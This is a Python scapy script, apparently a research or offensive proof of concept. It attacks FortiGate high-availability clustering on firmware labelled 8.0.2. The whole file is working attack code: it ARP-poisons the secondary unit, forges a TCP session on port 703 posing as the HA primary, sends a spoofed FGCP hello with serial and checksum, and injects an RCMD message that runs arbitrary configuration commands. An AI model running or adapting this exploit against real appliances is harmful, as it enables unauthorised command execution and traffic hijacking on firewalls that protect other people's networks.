#!/usr/bin/env python3
"""8.0.2 variant: impersonate the HA primary, optionally send the FGCP hello
(type 0x000e, serial+checksum) before the RCMD (type 0x000a).

Separate file on purpose; fgcp_direct.py (7.2.13/7.2.14) is left untouched.

    sudo python3 fgcp_direct_802.py --checksum <32 hex> "config system global
set alias \"pwned me1n 802\"
end
"
"""
import argparse
import random
import sys
import threading
import time

from scapy.all import (
    ARP, Ether, IP, TCP, Raw, conf, get_if_hwaddr, sendp, sniff,
)

from rcmd_payload import build_inner_802 as build_cmdforha

IFACE = "eth1"
OUR_MAC = get_if_hwaddr(IFACE)
SEC_MAC = "00:0c:29:ec:2d:c2"
SEC_IP = "169.254.0.2"
PRIM_IP = "169.254.0.1"
PRIM_SERIAL = b"FGT_PRIMARY_SERIAL"
FGCP = b"\x00\x00\x08\x00"
SPORT = random.randint(40000, 60000)

SRC_IP = PRIM_IP
DST_IP = SEC_IP


def frm(pkt, dst=None):
    if dst is None:
        dst = SEC_MAC
    return Ether(src=OUR_MAC, dst=dst, type=0x8893) / Raw(FGCP) / pkt


def parse(p):
    raw = bytes(p)
    if len(raw) < 18 or raw[12:14] != b"\x88\x93":
        return None
    try:
        return IP(raw[18:])
    except Exception:
        return None


def send_tcp(flags, seq, ack, payload=b""):
    p = IP(src=SRC_IP, dst=DST_IP) / TCP(sport=SPORT, dport=703, flags=flags, seq=seq, ack=ack)
    if payload:
        p = p / Raw(payload)
    sendp(frm(p), iface=IFACE, verbose=False)


def wait(timeout=5):
    out = []

    def stop(p):
        ip = parse(p)
        if ip is not None and ip[IP].src == DST_IP and ip.haslayer(TCP) and ip[TCP].sport == 703:
            out.append(ip)
            return True
        return False

    sniff(iface=IFACE, timeout=timeout, stop_filter=stop, store=False)
    return out[0] if out else None


def main():
    global SRC_IP, DST_IP, SEC_MAC, PRIM_SERIAL
    ap = argparse.ArgumentParser()
    ap.add_argument("cmd", nargs="?", default="config system global\nset alias RCMD_802\nend\n")
    ap.add_argument("--src-ip", default=SRC_IP)
    ap.add_argument("--dst-ip", default=DST_IP)
    ap.add_argument("--dst-mac", default=SEC_MAC)
    ap.add_argument("--serial", default=PRIM_SERIAL.decode())
    ap.add_argument("--checksum", default=None)
    ap.add_argument("--no-hello", action="store_true")
    ap.add_argument("--seq", type=lambda x: int(x, 0), default=24)
    ap.add_argument("--raw", action="store_true")
    ap.add_argument("--dump", action="store_true")
    ap.add_argument("--hello-only", action="store_true")
    args = ap.parse_args()
    SRC_IP, DST_IP, SEC_MAC = args.src_ip, args.dst_ip, args.dst_mac
    PRIM_SERIAL = args.serial.encode()
    cmd = args.cmd
    conf.iface = IFACE
    stop = threading.Event()
    arp = Ether(src=OUR_MAC, dst=SEC_MAC) / ARP(op=2, hwsrc=OUR_MAC, psrc=SRC_IP, hwdst=SEC_MAC, pdst=DST_IP)

    def poison():
        while not stop.is_set():
            sendp(arp, iface=IFACE, verbose=False)
            time.sleep(0.2)

    threading.Thread(target=poison, daemon=True).start()
    for _ in range(6):
        sendp(arp, iface=IFACE, verbose=False)
        time.sleep(0.08)
    isn = random.randint(1, 0x7FFFFFFF)
    print(f"[*] spoofing {SRC_IP} -> {OUR_MAC}; SYN to {DST_IP}:703 sport={SPORT}")
    send_tcp("S", isn, 0)
    p = wait()
    if not p or not (p[TCP].flags & 0x12) == 0x12:
        for _ in range(6):
            sendp(arp, iface=IFACE, verbose=False)
            time.sleep(0.08)
        send_tcp("S", isn, 0)
        p = wait()
    if not p or not (p[TCP].flags & 0x12) == 0x12:
        print("[-] no SYN-ACK from secondary")
        stop.set()
        return 1
    srv_seq = p[TCP].seq
    print(f"[+] SYN-ACK seq={srv_seq}")
    send_tcp("A", isn + 1, srv_seq + 1)
    our_next = isn + 1

    if not args.no_hello and args.checksum:
        cks = bytes.fromhex(args.checksum.replace(":", "").strip())
        if len(cks) != 16:
            print(f"[-] checksum must be 16 bytes, got {len(cks)}")
            stop.set()
            return 1
        hello = (0x000E).to_bytes(2, "little") + (0x0014).to_bytes(2, "little") \
            + (32).to_bytes(4, "little") + PRIM_SERIAL + cks
        print(f"[*] sending hello serial={PRIM_SERIAL.decode()} checksum={cks.hex()}")
        send_tcp("PA", our_next, srv_seq + 1, hello)
        our_next += len(hello)
        r = wait(timeout=4)
        if r:
            rp = bytes(r[TCP].payload)
            print(f"[+] hello response {len(rp)} bytes {rp[:64].hex()}")
            if args.dump:
                print("[dump] " + rp.hex())
            if len(rp) >= 8:
                print(f"    type=0x{int.from_bytes(rp[0:2], 'little'):04x} "
                      f"seq={int.from_bytes(rp[2:4], 'little')} "
                      f"len={int.from_bytes(rp[4:8], 'little')}")
            srv_seq = r[TCP].seq + len(rp) - 1
            send_tcp("A", our_next, srv_seq + 1)
        else:
            print("[-] no hello response")

    if args.hello_only:
        stop.set()
        return 0

    inner = (cmd.encode() + b"\x00") if args.raw else build_cmdforha(cmd.encode())
    msg = (0x0A).to_bytes(2, "little") + args.seq.to_bytes(2, "little") \
        + len(inner).to_bytes(4, "little") + inner
    print(f"[*] sending RCMD len={len(inner)} cmd={cmd!r}")
    send_tcp("PA", our_next, srv_seq + 1, msg)
    r = wait(timeout=4)
    if r:
        pl = bytes(r[TCP].payload)
        print(f"[+] reply {len(pl)} bytes {pl.hex()}")
    else:
        print("[-] no reply")
    stop.set()
    return 0


if __name__ == "__main__":
    sys.exit(main())
